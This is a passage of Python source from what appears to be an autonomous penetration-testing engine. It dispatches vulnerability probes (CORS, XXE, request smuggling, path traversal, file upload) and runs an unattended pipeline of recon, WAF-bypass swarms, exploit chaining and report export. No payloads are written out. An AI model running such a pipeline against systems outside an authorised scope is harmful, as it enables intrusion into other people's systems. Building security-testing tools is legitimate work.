                        cell_status = "VULNERABLE"
                        audit_notes = f"Permissive CORS: {cors_res.get('evidence')}"
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="CORS_MISCONFIG",
                            title="Permissive CORS Configuration (Arbitrary Origin Reflection)",
                            severity="HIGH",
                            evidence=cors_res.get("evidence", ""),
                            description="The server reflects arbitrary Origin headers in Access-Control-Allow-Origin.",
                            remediation="Enforce a strict allowlist of trusted origins and avoid credentialed wildcard CORS.",
                            matched_log=matched_log,
                            oracle_meta=cors_res,
                        )
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "CORS probe completed; arbitrary origin not accepted."

                elif cat == "OPEN_REDIRECT":
                    redir_res = await _probe_open_redirect(
                        ep_url, ep_method,
                        _replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                        project=self.project,
                    )
                    if redir_res:
                        cell_status = "VULNERABLE"
                        audit_notes = f"Open redirect confirmed on parameter '{redir_res.get('parameter')}'."
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="OPEN_REDIRECT",
                            title="Open Redirect",
                            severity="MEDIUM",
                            evidence=redir_res.get("evidence", ""),
                            description="Untrusted redirect parameter allows navigation to attacker-controlled domains.",
                            remediation="Validate redirect targets against a strict allowlist or only allow relative paths.",
                            matched_log=matched_log,
                            parameter=redir_res.get("parameter"),
                            payload=redir_res.get("location"),
                            oracle_meta=redir_res,
                        )
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "Open redirect probes completed; no external redirect observed."

                elif cat == "XXE_DESERIALIZE":
                    if ep_method in ("POST", "PUT", "PATCH"):
                        xxe_res = await _probe_xxe(
                            ep_url, ep_method,
                            _replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                            project=self.project,
                        )
                        if xxe_res:
                            cell_status = "VULNERABLE"
                            audit_notes = f"XXE confirmed via external entity expansion ({xxe_res.get('signature')})."
                            finding_id = await persist_synthetic_finding(
                                project=self.project, url=ep_url, method=ep_method,
                                category="XXE_DESERIALIZE",
                                title="XML External Entity (XXE) Injection",
                                severity="HIGH",
                                evidence=xxe_res.get("evidence", ""),
                                description="XML parser resolves external entities/DIS allowing local file disclosure.",
                                remediation="Disable external entities and DTD processing in the XML parser.",
                                matched_log=matched_log,
                                oracle_meta=xxe_res,
                            )
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = "XXE probes completed; no external entity expansion observed."
                    else:
                        cell_status = "SKIPPED"
                        audit_notes = "Skipped XXE_DESERIALIZE: endpoint method does not accept a body."

                elif cat == "REQUEST_SMUGGLING":
                    smug_res = await _probe_request_smuggling(
                        ep_url,
                        _replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                        project=self.project,
                    )
                    if smug_res:
                        cell_status = "VULNERABLE"
                        audit_notes = f"Request smuggling anomaly ({smug_res.get('variant')}): {smug_res.get('evidence')}"
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="REQUEST_SMUGGLING",
                            title=f"HTTP Request Smuggling ({smug_res.get('variant')})",
                            severity="CRITICAL",
                            evidence=smug_res.get("evidence", ""),
                            description="Conflicting Content-Length/Transfer-Encoding headers are interpreted inconsistently across proxies.",
                            remediation="Reject ambiguous requests with both CL and TE headers at the edge proxy.",
                            matched_log=matched_log,
                            oracle_meta=smug_res,
                        )
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "Request smuggling probes completed; no desync indicator observed."

                elif cat == "LFI_PATH_TRAVERSAL":
                    lfi_res = await _probe_lfi(
                        ep_url, ep_method, ep_params,
                        _replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                        matched_log,
                        project=self.project,
                    )
                    if lfi_res:
                        cell_status = "VULNERABLE"
                        audit_notes = f"LFI/Path Traversal confirmed on parameter '{lfi_res.get('parameter')}' with payload '{lfi_res.get('payload')}'."
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="LFI_PATH_TRAVERSAL",
                            title="Local File Inclusion / Path Traversal",
                            severity="HIGH",
                            evidence=lfi_res.get("evidence", ""),
                            description="User-controlled parameter is used to build a filesystem path without canonicalization.",
                            remediation="Resolve paths with a strict allowlist, reject traversal sequences, and avoid user input in file paths.",
                            matched_log=matched_log,
                            parameter=lfi_res.get("parameter"),
                            payload=lfi_res.get("payload"),
                            oracle_meta=lfi_res,
                        )
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "LFI/path traversal payloads sent; no file disclosure observed."

                elif cat == "FILE_UPLOAD":
                    ct_req = ""
                    if matched_log:
                        ct_req = str((_load_json_dict(matched_log.request_headers) or {}).get("Content-Type", "")).lower()
                    looks_upload = (
                        ep_method in ("POST", "PUT", "PATCH")
                        and ("upload" in ep_url.lower() or "file" in ep_url.lower()
                             or "multipart/form-data" in ct_req
                             or "file" in json.dumps(ep_params).lower())
                    )
                    if looks_upload:
                        up_res = await audit_file_upload_engine(
                            url_or_log_id=str(matched_log.id) if matched_log else ep_url,
                            field_name="file",
                            project=self.project,
                            allow_exploit=False,
                        )
                        vulns = (up_res or {}).get("vulnerabilities") or []
                        if vulns or (up_res or {}).get("verdict") == "VULNERABLE":
                            v0 = vulns[0] if vulns else {}
                            cell_status = "VULNERABLE"
                            audit_notes = f"Unrestricted file upload weakness: {v0.get('type', 'UPLOAD')}."
                            finding_id = await persist_synthetic_finding(
                                project=self.project, url=ep_url, method=ep_method,
                                category="FILE_UPLOAD",
                                title=v0.get("title") or "Unrestricted File Upload",
                                severity=v0.get("severity", "HIGH"),
                                evidence=v0.get("evidence") or audit_notes,
                                description="Upload handler accepts dangerous file types or bypassable validation.",
                                remediation="Validate extension, MIME type, and magic bytes server-side; store uploads outside webroot.",
                                matched_log=matched_log,
                                oracle_meta={"upload": v0},
                            )
                        elif (up_res or {}).get("status") == "ERROR":
                            cell_status = "BLOCKED"
                            audit_notes = f"Upload probe blocked/errored: {(up_res or {}).get('error', 'unknown')}"
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = "File upload audit completed; validation holds."
                    else:
                        cell_status = "SKIPPED"
                        audit_notes = "Skipped FILE_UPLOAD: endpoint does not appear to accept file uploads."

                self.circuit_breaker.check_recent_db_logs(self.project)
            except ScopeBlockedError as ex:
                cell_status = "NOT_APPLICABLE"
                audit_notes = f"Probe blocked by scope/route guard: {ex.reason}"
            except Exception as ex:
                cell_status = "SKIPPED"
                audit_notes = f"Probe skipped/errored: {ex}"

            # Update matrix cell
            update_matrix_cell(
                project=self.project,
                endpoint_id=ep.id,
                vuln_category=cat,
                status=cell_status,
                notes=audit_notes,
                finding_id=finding_id
            )

    async def run_coverage_driven_pass(
        self,
        max_cells: int = 20,
        categories: Optional[List[str]] = None,
    ) -> Dict[str, Any]:
        """
        Consumes next_untested_cells() for this project and executes exactly those
        audit cells (including SKIPPED/TESTING/BLOCKED retries), then reports the
        coverage delta. Used by campaign_orchestrator's coverage-driven executor track.
        """
        from backend.coverage_matrix import next_untested_cells, coverage_score

        before = coverage_score(self.project)
        cells = next_untested_cells(self.project, limit=max_cells, categories=categories)
        if not cells:
            return {
                "cells_targeted": 0,
                "cells_executed": 0,
                "categories": [],
                "before_coverage_percentage": before.get("coverage_percentage", 0.0),
                "after_coverage_percentage": before.get("coverage_percentage", 0.0),
                "before": before,
                "after": before,
                "results": [],
            }

        ep_ids = sorted({c["endpoint_id"] for c in cells})
        db = SessionLocal()
        try:
            eps = (
                db.query(TargetEndpoint)
                .options(joinedload(TargetEndpoint.asset))
                .filter(TargetEndpoint.id.in_(ep_ids))
                .all()
            )
            ep_map = {e.id: e for e in eps}
        finally:
            db.close()

        sem = asyncio.Semaphore(self.concurrency)
        self._bola_scan_cache = None
        self._bola_scan_lock = asyncio.Lock()
        tasks = []
        executed_cells = []
        for cell in cells:
            ep = ep_map.get(cell["endpoint_id"])
            if ep is None:
                continue
            tasks.append(self.audit_endpoint_category(ep, cell["category"], sem))
            executed_cells.append({
                "endpoint_id": cell["endpoint_id"],
                "url": cell.get("url", ""),
                "category": cell["category"],
                "previous_status": cell.get("current_status", "UNTESTED"),
                "attempts": cell.get("attempts", 0),
                "blocked_reason": cell.get("blocked_reason"),
            })

        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)

        after = coverage_score(self.project)
        return {
            "cells_targeted": len(cells),
            "cells_executed": len(tasks),
            "categories": sorted({c["category"] for c in cells}),
            "before_coverage_percentage": before.get("coverage_percentage", 0.0),
            "after_coverage_percentage": after.get("coverage_percentage", 0.0),
            "before": before,
            "after": after,
            "results": executed_cells,
        }

    async def run(self) -> Dict[str, Any]:
        """Executes the full 7-phase Zero-Human-Interaction autonomous pipeline."""
        await self._emit_telemetry(f"Starting Zero-Human-Interaction Autonomous Pentest on: {self.target} (Goal: {self.goal})")

        # ======================================================================
        # PHASE 1: TARGET CLASSIFICATION & RECON
        # ======================================================================
        self.current_phase = "PHASE_1_RECON"
        target_info = classify_target_input(self.target)
        target_category = target_info.get("category", "WEB_SPA")
        target_type = target_info.get("target_type", "UNKNOWN")
        await self._emit_telemetry(f"Phase 1: Target classified as [{target_category} / {target_type}]. Initializing recon...")

        parsed_url = urllib.parse.urlparse(self.target if "://" in self.target else f"http://{self.target}")
        target_domain = parsed_url.hostname or self.target
        target_web_url = self.target if "://" in self.target else f"http://{self.target}"

        # Subdomain & Scope expansion
        try:
            recon_res = await asyncio.to_thread(
                auto_ingest_scope_targets, domain=target_domain, project=self.project, auto_probe_takeover=True
            )
            await self._emit_telemetry(f"Scope recon completed: {recon_res.get('total_subdomains_discovered', 0)} subdomains registered.")
        except Exception as ex:
            await self._emit_telemetry(f"Scope recon notice: {ex}", "WARN")

        # ======================================================================
        # PHASE 2: EXHAUSTIVE ATTACK SURFACE MAPPING
        # ======================================================================
        self.current_phase = "PHASE_2_SURFACE_MAPPING"
        await self._emit_telemetry(f"Phase 2: Crawling & mapping 100% of attack surface on {target_web_url}...")
        spider_results = {}
        try:
            spider_results = await crawl_and_map_target(
                root_url=target_web_url,
                max_depth=3,
                max_pages=self.max_pages,
                project=self.project,
                enable_spa=True
            )
            await self._emit_telemetry(f"Spidering completed: {spider_results.get('endpoints_discovered_count', 0)} endpoints discovered.")
        except Exception as ex:
            await self._emit_telemetry(f"Spidering notice: {ex}", "WARN")

        # Mine JavaScript assets for secrets and hidden API routes
        scripts = spider_results.get("scripts", [])
        if scripts:
            await self._emit_telemetry(f"Mining {len(scripts[:8])} discovered JavaScript bundles for hidden API routes...")
            for s_url in scripts[:8]:
                try:
                    await mine_javascript(content_or_url=s_url, project=self.project)
                except Exception:
                    pass

        # Spec inference for discovered paths
        try:
            await asyncio.to_thread(infer_endpoints_from_observed, project=self.project, base_url=target_web_url)
        except Exception:
            pass

        # Deep Tech Stack Fingerprinting across target domain & assets
        try:
            probe_headers: Dict[str, str] = {}
            probe_body: str = ""
            probe_status: Optional[int] = None
            _probe_ok = False
            _probe_reason = ""
            try:
                from backend.scope_policy import check_outbound_scope
                _probe_ok, _probe_reason = await check_outbound_scope(self.project, target_web_url)
            except Exception as _scope_ex:
                _probe_ok, _probe_reason = False, str(_scope_ex)
            if not _probe_ok:
                await self._emit_telemetry(f"Initial tech probe blocked by scope guard: {_probe_reason}", "WARN")
            else:
                try:
                    from backend.custom_headers import apply_custom_headers, request_with_safe_redirects
                    _probe_req_headers = apply_custom_headers({}, self.project, target_web_url)
                    async with httpx.AsyncClient(verify=False, timeout=5.0, follow_redirects=False) as probe_client:
                        probe_resp = await request_with_safe_redirects(
                            probe_client, "GET", target_web_url, headers=_probe_req_headers,
                            project=self.project, check_initial_scope=True,
                        )
                        probe_headers = dict(probe_resp.headers)
                        probe_body = probe_resp.text
                        probe_status = probe_resp.status_code
                        self.circuit_breaker.record_response_code(probe_status)
                except Exception as probe_ex:
                    await self._emit_telemetry(f"Initial tech probe notice for {target_web_url}: {probe_ex}", "WARN")

            fp_res = fingerprint_tech_stack(
                url=target_web_url,
                response_headers=probe_headers,
                response_body=probe_body,
                status_code=probe_status
            )
            enrich_target_asset_with_fingerprint(host=target_domain, project=self.project, fingerprint=fp_res)
            await self._emit_telemetry(f"Tech stack fingerprinted: [{fp_res.get('primary_stack')}] ({fp_res.get('confidence')} confidence). Framework: {fp_res.get('framework_details')}.")
        except Exception as ex:
            await self._emit_telemetry(f"Tech fingerprint notice: {ex}", "WARN")

        # ======================================================================
        # PHASE 3: COVERAGE MATRIX INITIALIZATION
        # ======================================================================
        self.current_phase = "PHASE_3_COVERAGE_MATRIX"
        initial_matrix = build_coverage_matrix_for_project(self.project)
        total_ep_count = initial_matrix.get("total_endpoints", 0)
        await self._emit_telemetry(f"Phase 3: Coverage Matrix established across {total_ep_count} registered endpoints ({initial_matrix.get('total_cells', 0)} total audit cells).")

        # ======================================================================
        # PHASE 4: EXHAUSTIVE MULTI-CATEGORY AUDITING LOOP
        # ======================================================================
        self.current_phase = "PHASE_4_EXHAUSTIVE_AUDITING"
        await self._emit_telemetry(f"Phase 4: Executing exhaustive vulnerability test matrix across all endpoints (Concurrency: {self.concurrency})...")

        db = SessionLocal()
        endpoints_to_audit = []
        try:
            query = db.query(TargetEndpoint).join(TargetAsset).options(joinedload(TargetEndpoint.asset)).filter(TargetAsset.project == self.project)
            endpoints_to_audit = query.order_by(TargetEndpoint.id.asc()).all()
        finally:
            db.close()

        sem = asyncio.Semaphore(self.concurrency)
        self._bola_scan_cache = None
        self._bola_scan_lock = asyncio.Lock()

        audit_tasks = []
        for ep in endpoints_to_audit:
            for cat in VULN_TEST_CATEGORIES:
                audit_tasks.append(self.audit_endpoint_category(ep, cat, sem))

        if audit_tasks:
            await asyncio.gather(*audit_tasks, return_exceptions=True)

        await self._emit_telemetry(f"Phase 4 completed: Executed {len(audit_tasks)} systematic vulnerability audit probes.")

        # ======================================================================
        # PHASE 4.5: SPECIALIZED WORKER SWARM AUGMENTATION
        # ======================================================================
        self.current_phase = "PHASE_4_5_SPECIALIZED_SWARM"
        try:
            from backend.worker_swarm import run_specialized_swarm
            swarm_targets = [ep.url for ep in endpoints_to_audit if ep.url][:5] or [target_web_url]
            bl_swarm = await run_specialized_swarm(
                "business_logic", swarm_targets, project=self.project, concurrency=min(self.concurrency, 3)
            )
            self.swarm_results = {"business_logic": bl_swarm.get("aggregation", {})}
            bl_findings = bl_swarm.get("aggregation", {}).get("total_findings", 0)
            if bl_findings:
                await self._emit_telemetry(f"Specialized BUSINESS_LOGIC swarm reported {bl_findings} finding(s).")
            try:
                from backend.waf_mutator import get_waf_profile
                if get_waf_profile(project=self.project):
                    waf_swarm = await run_specialized_swarm(
                        "waf", swarm_targets[:3], project=self.project, concurrency=2
                    )
                    self.swarm_results["waf"] = waf_swarm.get("aggregation", {})
                    await self._emit_telemetry(
                        f"Specialized WAF_BYPASS swarm reported {waf_swarm.get('aggregation', {}).get('total_findings', 0)} bypass candidate(s)."
                    )
            except Exception as ex:
                await self._emit_telemetry(f"WAF swarm notice: {ex}", "WARN")
        except Exception as ex:
            await self._emit_telemetry(f"Specialized swarm augmentation notice: {ex}", "WARN")

        # ======================================================================
        # PHASE 5: DETERMINISTIC GROUND-TRUTH VERIFICATION GATE
        # ======================================================================
        self.current_phase = "PHASE_5_VERIFICATION_GATE"
        await self._emit_telemetry("Phase 5: Submitting vulnerability candidates to Ground-Truth Verification Oracles...")
        db = SessionLocal()
        confirmed_findings = []
        try:
            candidates = db.query(Finding).join(HttpLog).filter(
                HttpLog.project == self.project
            ).all()

            for f in candidates:
                ver_res = await verify_vulnerability_candidate(
                    finding_id=f.id,
                    project=self.project
                )
                if ver_res.get("is_confirmed"):
                    confirmed_findings.append({"id": f.id, "title": f.title})
                    await self._emit_telemetry(f"Finding #{f.id} ({f.title}) verified with Ground-Truth Oracle!")
        finally:
            db.close()

        # ======================================================================
        # PHASE 6: MULTI-HOP EXPLOIT CHAINING
        # ======================================================================
        self.current_phase = "PHASE_6_EXPLOIT_CHAINS"
        await self._emit_telemetry("Phase 6: Synthesizing multi-hop exploit chains & Cloud IMDSv2 pivots...")
        chains_res = {}
        try:
            chains_res = await asyncio.to_thread(synthesize_exploit_chains, project=self.project, min_confidence=0.5)
            await self._emit_telemetry(f"Exploit chains synthesized: {chains_res.get('synthesized_chains_count', 0)} viable kill paths identified.")
        except Exception as ex:
            await self._emit_telemetry(f"Exploit chainer notice: {ex}", "WARN")

        # ======================================================================
        # PHASE 7: CLEAN DELIVERABLES SYNTHESIS ("TERIMA BERSIH")
        # ======================================================================
        self.current_phase = "PHASE_7_DELIVERABLES_SYNTHESIS"
        await self._emit_telemetry("Phase 7: Synthesizing complete clean deliverables (Markdown Report, SARIF v2.1.0, Nuclei YAML)...")

        db = SessionLocal()
        try:
            # 1. Executive Bug Bounty Markdown Report
            md_report = generate_markdown_report(project_name=self.project, db=db)

            # 2. OASIS SARIF v2.1.0 JSON Compliance Export
            sarif_export = generate_sarif_export(project_name=self.project, db=db)

            # 3. Reproducible Nuclei YAML Templates
            nuclei_pocs = []
            for f in confirmed_findings[:5]:
                try:
                    n_tmpl = export_finding_to_nuclei(finding_id=f["id"])
                    nuclei_pocs.append({
                        "finding_id": f["id"],
                        "title": f["title"],
                        "template_yaml": n_tmpl
                    })
                except Exception:
                    pass

            # 4. 100% Coverage Audit Report
            coverage_audit = get_coverage_audit_report(self.project, db=db)

        finally:
            db.close()

        self.current_phase = "COMPLETED"
        await self._emit_telemetry("All phases complete! Delivering clean, production-ready pentest bundle.")

        deliverables_bundle = {
            "markdown_report": md_report,
            "sarif_data": sarif_export,
            "nuclei_templates": nuclei_pocs,
            "coverage_report": coverage_audit
        }

        result_summary = {
            "status": "COMPLETED",
            "engine_id": self.engine_id,
            "target": self.target,
            "project": self.project,
            "goal": self.goal,
            "started_at": self.started_at,
            "completed_at": datetime.now().isoformat(),
            "target_classification": target_info,
            "summary": {
                "total_endpoints_discovered": coverage_audit.get("total_endpoints", 0),
                "total_cells_audited": coverage_audit.get("tested_cells_count", 0),
                "coverage_percentage": coverage_audit.get("coverage_percentage", 0.0),
                "is_fully_covered": coverage_audit.get("is_fully_covered", False),
                "confirmed_vulnerabilities": len(confirmed_findings),
                "exploit_chains_count": chains_res.get("synthesized_chains_count", 0),
                "swarm_results": getattr(self, "swarm_results", {})
            },
            "deliverables": deliverables_bundle
        }

        # Persist CampaignRecord in database
        db = SessionLocal()
        try:
            rec = CampaignRecord(
                campaign_id=self.engine_id,
                project=self.project,
                status="COMPLETED",
                current_phase="COMPLETED",
                target_input=self.target,
                started_at=self.started_at,
                completed_at=datetime.now().isoformat(),
                report_json=json.dumps(result_summary, default=str)
            )
            db.add(rec)
            db.commit()
        except Exception:
            db.rollback()
        finally:
            db.close()

        return result_summary


def run_autonomous_pentest(
    target: str,
    project: str = "default",
    goal: str = "full_coverage",
    max_pages: int = 25,
    concurrency: int = 4,
    deep_verify: bool = True
) -> Dict[str, Any]:
    """Synchronous runner for AutonomousPentestEngine."""
    engine = AutonomousPentestEngine(
        target=target,
        project=project,
        goal=goal,
        max_pages=max_pages,
        concurrency=concurrency,
        deep_verify=deep_verify
    )
    return asyncio.run(engine.run())
